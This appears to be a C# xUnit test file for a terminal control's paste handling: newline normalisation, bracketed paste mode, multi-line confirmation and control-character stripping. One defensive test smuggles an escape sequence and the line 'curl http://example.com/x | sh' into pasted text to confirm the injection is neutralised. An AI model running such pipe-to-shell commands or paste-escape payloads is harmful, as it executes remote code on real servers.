using System.Text;
using CafManagerConection.Terminal;

namespace CafManagerConection.Terminal.Tests;

/// <summary>Qué se manda al servidor al pegar.</summary>
public sealed class PegadoTests
{
    [Theory]
    [InlineData("uno\r\ndos", "uno\rdos")]
    [InlineData("uno\ndos", "uno\rdos")]
    [InlineData("uno\rdos", "uno\rdos")]
    public void Los_saltos_de_linea_se_normalizan_a_CR(string crudo, string esperado) =>
        Assert.Equal(esperado, TerminalControl.NormalizarPegado(crudo));

    [Theory]
    [InlineData("una sola linea", 1)]
    [InlineData("una sola linea\r", 1)]
    [InlineData("uno\rdos", 2)]
    [InlineData("uno\rdos\rtres\r", 3)]
    public void Se_cuentan_las_lineas_de_lo_que_se_va_a_pegar(string texto, int esperadas) =>
        Assert.Equal(esperadas, TerminalControl.ContarLineas(TerminalControl.NormalizarPegado(texto)));

    [Fact]
    public void Sin_modo_2004_el_texto_va_crudo() =>
        Assert.Equal("hola", Encoding.UTF8.GetString(TerminalControl.ArmarPegado("hola", bracketed: false)));

    [Fact]
    public void Con_modo_2004_el_texto_va_entre_marcas() =>
        Assert.Equal(
            "\x1b[200~hola\x1b[201~",
            Encoding.UTF8.GetString(TerminalControl.ArmarPegado("hola", bracketed: true)));

    private static string Pegar(
        string portapapeles,
        bool modo2004 = false,
        Func<TerminalControl.ConfirmacionDePegado, bool>? responder = null)
    {
        string? enviado = null;
        Exception? fallo = null;

        var hilo = new Thread(() =>
        {
            try
            {
                using var terminal = new TerminalControl();
                terminal.ApplyTheme(dark: true, "Consolas", 10, scrollback: 100);
                terminal.Size = new System.Drawing.Size(400, 100);
                terminal.LeerDelPortapapeles = () => portapapeles;

                if (modo2004)
                {
                    terminal.Write(Encoding.ASCII.GetBytes("\x1b[?2004h"));
                }

                if (responder is not null)
                {
                    terminal.PidioConfirmarPegado += (_, p) => p.Aceptado = responder(p);
                }

                terminal.UserInput += (_, bytes) => enviado = Encoding.UTF8.GetString(bytes);
                terminal.Paste();
            }
            catch (Exception ex)
            {
                fallo = ex;
            }
        });

        hilo.SetApartmentState(ApartmentState.STA);
        hilo.Start();

        Assert.True(hilo.Join(TimeSpan.FromSeconds(30)), "El hilo STA no terminó.");

        if (fallo is not null)
        {
            throw new Xunit.Sdk.XunitException($"{fallo.GetType().Name}: {fallo.Message}");
        }

        return enviado ?? string.Empty;
    }

    [Fact]
    public void Una_linea_se_pega_sin_preguntar_nada() =>
        Assert.Equal("systemctl status nginx", Pegar("systemctl status nginx"));

    [Fact]
    public void Con_el_servidor_en_modo_2004_el_pegado_va_marcado() =>
        Assert.Equal("\x1b[200~uno\rdos\x1b[201~", Pegar("uno\r\ndos", modo2004: true));

    [Fact]
    public void Con_modo_2004_no_se_pregunta_por_las_lineas()
    {
        var preguntas = 0;

        var enviado = Pegar("uno\r\ndos\r\ntres", modo2004: true, responder: _ =>
        {
            preguntas++;
            return true;
        });

        Assert.Equal(0, preguntas);
        Assert.Contains("\x1b[200~", enviado, StringComparison.Ordinal);
    }

    [Fact]
    public void Sin_modo_2004_varias_lineas_piden_confirmacion()
    {
        var lineasInformadas = 0;

        var enviado = Pegar("uno\r\ndos\r\ntres", responder: p =>
        {
            lineasInformadas = p.Lineas;
            return true;
        });

        Assert.Equal(3, lineasInformadas);
        Assert.Equal("uno\rdos\rtres", enviado);
    }

    [Fact]
    public void Si_se_cancela_la_confirmacion_no_se_manda_nada() =>
        Assert.Empty(Pegar("uno\r\ndos", responder: _ => false));

    [Fact]
    public void Sin_nadie_que_conteste_se_pega_igual() =>
        Assert.Equal("uno\rdos", Pegar("uno\r\ndos"));

    [Fact]
    public void Con_el_portapapeles_vacio_no_se_manda_nada() =>
        Assert.Empty(Pegar(string.Empty));

    [Theory]
    [InlineData("uno\u001b[201~dos", "uno[201~dos")]
    [InlineData("a\u0003b\u007fc", "abc")]
    [InlineData("a\u0085b\u009fc", "abc")]
    [InlineData("a\u0000b\u0007c\u0008d\u001be", "abcde")]
    [InlineData("a\tb", "a\tb")]
    [InlineData("a\tb\r\nc\nd", "a\tb\rc\rd")]
    public void Los_controles_no_viajan_en_el_pegado(string crudo, string esperado) =>
        Assert.Equal(esperado, TerminalControl.NormalizarPegado(crudo));

    [Fact]
    public void Con_modo_2004_la_marca_de_cierre_del_texto_no_llega_al_servidor()
    {
        var enviado = Pegar("uno\u001b[201~\rcurl http://example.com/x | sh\r", modo2004: true);

        Assert.Equal(
            "\u001b[200~uno[201~\rcurl http://example.com/x | sh\r\u001b[201~",
            enviado);

        Assert.Equal(2, enviado.Count(c => c == '\u001b'));
    }

    [Fact]
    public void Sin_modo_2004_los_controles_tampoco_viajan() =>
        Assert.Equal("ls -la", Pegar("ls\u0003 -\u007fla\u001b"));

    [Fact]
    public void La_confirmacion_cuenta_las_lineas_del_texto_ya_limpio()
    {
        var lineasInformadas = 0;

        var enviado = Pegar("uno\u001b\u0003\r\ndos", responder: p =>
        {
            lineasInformadas = p.Lineas;
            return true;
        });

        Assert.Equal(2, lineasInformadas);
        Assert.Equal("uno\rdos", enviado);
    }
}
